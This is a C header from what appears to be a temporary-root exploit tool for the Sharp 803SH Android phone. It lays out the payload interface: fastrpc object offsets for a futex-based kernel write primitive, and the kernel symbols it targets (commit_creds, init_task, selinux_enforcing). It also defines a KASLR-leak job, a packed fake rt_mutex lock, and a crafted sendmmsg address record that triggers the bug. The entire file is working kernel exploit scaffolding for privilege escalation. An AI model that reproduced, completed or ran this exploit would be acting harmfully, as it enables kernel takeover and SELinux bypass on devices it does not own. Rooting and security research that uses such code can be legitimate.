/*
 * Shared payload ABI for the Sharp 803SH temporary-root tool.
 *
 * The payloads are compiled into the same r803 executable as main.c.  The
 * parent passes real kernel addresses through these structs; nothing is
 * exchanged through environment variables or files.
 */
#ifndef SHARP803_PAYLOADS_H
#define SHARP803_PAYLOADS_H

#include <stddef.h>
#include <stdint.h>

/* Offsets in the fastrpc objects touched by the futex write primitive. */
#define FRPC_MAPS_FIRST_OFFSET 0x10    /* fl->maps.first */
#define GFA_DEV_OFFSET          0xd8    /* gfa.dev */
#define PERF_NODE_TO_FL_OFFSET  0x90    /* perf hlist node -> fl base */

/* Kernel addresses for one running kernel, derived from the leaked gfa. */
struct root_addresses {
    uint64_t gfa;              /* kimage address of the gfa object */
    uint64_t commit_creds;
    uint64_t override_creds;   /* used as the fake dma_ops callback */
    uint64_t root_user;
    uint64_t init_user_ns;
    uint64_t init_groups;
    uint64_t init_task;        /* also used as the fake rb/hlist node */
    uint64_t selinux_enforcing;
};

enum root_mode {
    ROOT_MODE_ZERO_WRITE,
    ROOT_MODE_ESCALATE,
};

struct root_job {
    enum root_mode mode;
    struct root_addresses addr;
    uint64_t write_target;     /* ROOT_MODE_ZERO_WRITE only */
    uint64_t write_value;
};

struct kaslr_job {
    int refs;                  /* 1 = read apps, 2 = probe, 3 = self-test */
    int dry;                   /* place the datagram, do not trigger */
};

/*
 * Overlay for the futex/rt_mutex structures in a fake payload object.
 * It is packed because waiter_lock is deliberately unaligned.
 */
struct fake_lock {
    uint64_t rb_parent_color;   /* +0x00 */
    uint64_t rb_right;          /* +0x08 */
    uint64_t wait_lock;         /* +0x10 */
    void *waiters_rb_node;      /* +0x18 */
    void *waiters_leftmost;     /* +0x20 */
    void *owner;                /* +0x28 */
    uint32_t pad_30;            /* +0x30 */
    void *waiter_lock;          /* +0x34 */
    uint32_t pad_3c;            /* +0x3c */
    uint32_t waiter_prio;       /* +0x40 */
} __attribute__((packed));

_Static_assert(sizeof(struct fake_lock) == 0x44, "fake_lock size");
_Static_assert(offsetof(struct fake_lock, waiter_lock) == 0x34, "fake_lock.waiter_lock");
_Static_assert(offsetof(struct fake_lock, waiter_prio) == 0x40, "fake_lock.waiter_prio");

/* Address record passed as msg_name to sendmmsg (88 bytes). */
struct trigger_addr {
    uint16_t family;            /* 0x00 */
    uint8_t pad_02[6];          /* 0x02..0x07 */
    uint64_t rb_parent;         /* 0x08 */
    uint64_t unused_10;         /* 0x10 */
    uint64_t rb_left;           /* 0x18 */
    uint8_t pad_20[0x18];       /* 0x20..0x37 */
    uint64_t node;              /* 0x38 */
    uint64_t lock;              /* 0x40 */
    uint32_t prio;              /* 0x48 */
    uint8_t pad_4c[0x0c];       /* 0x4c..0x57 */
} __attribute__((packed));

_Static_assert(sizeof(struct trigger_addr) == 0x58, "trigger_addr size");

int kaslr_payload_run(const struct kaslr_job *job);
int root_payload_run(const struct root_job *job);

#endif
